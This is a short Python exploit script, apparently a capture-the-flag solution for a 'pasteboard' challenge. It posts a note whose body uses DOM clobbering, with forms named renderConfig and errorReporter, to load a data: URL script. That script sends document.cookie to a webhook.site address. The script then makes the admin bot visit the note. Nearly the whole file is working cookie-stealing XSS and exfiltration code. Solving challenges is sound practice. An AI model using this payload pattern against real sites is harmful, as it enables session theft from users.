#!/usr/bin/env python3
import requests
import urllib.parse
import sys

TARGET = "https://pasteboard-5e194e675923a135.chals.uoftctf.org"

# Simple cookie steal - the cookie SHOULD be readable
js = '''fetch("https://webhook.site/c2f01d8f-8f91-4f35-9e4c-2e1e0c57d000?flag="+encodeURIComponent(document.cookie))'''

encoded_js = urllib.parse.quote(js, safe='')
payload = f'<form id="renderConfig"><input name="mode" value="x"></form><form id="errorReporter"><input name="path" value="data:text/javascript,{encoded_js}"></form>'

resp = requests.post(f"{TARGET}/note/new", data={"title":"x","body":payload}, allow_redirects=False)
note_path = resp.headers.get('Location')
print(f"Note: {note_path}")

bot_url = f"http://127.0.0.1:5000{note_path}"
resp = requests.post(f"{TARGET}/report", data={"url":bot_url})
print(f"Submitted: {resp.status_code}")
print("Check: https://webhook.site/#!/c2f01d8f-8f91-4f35-9e4c-2e1e0c57d000")
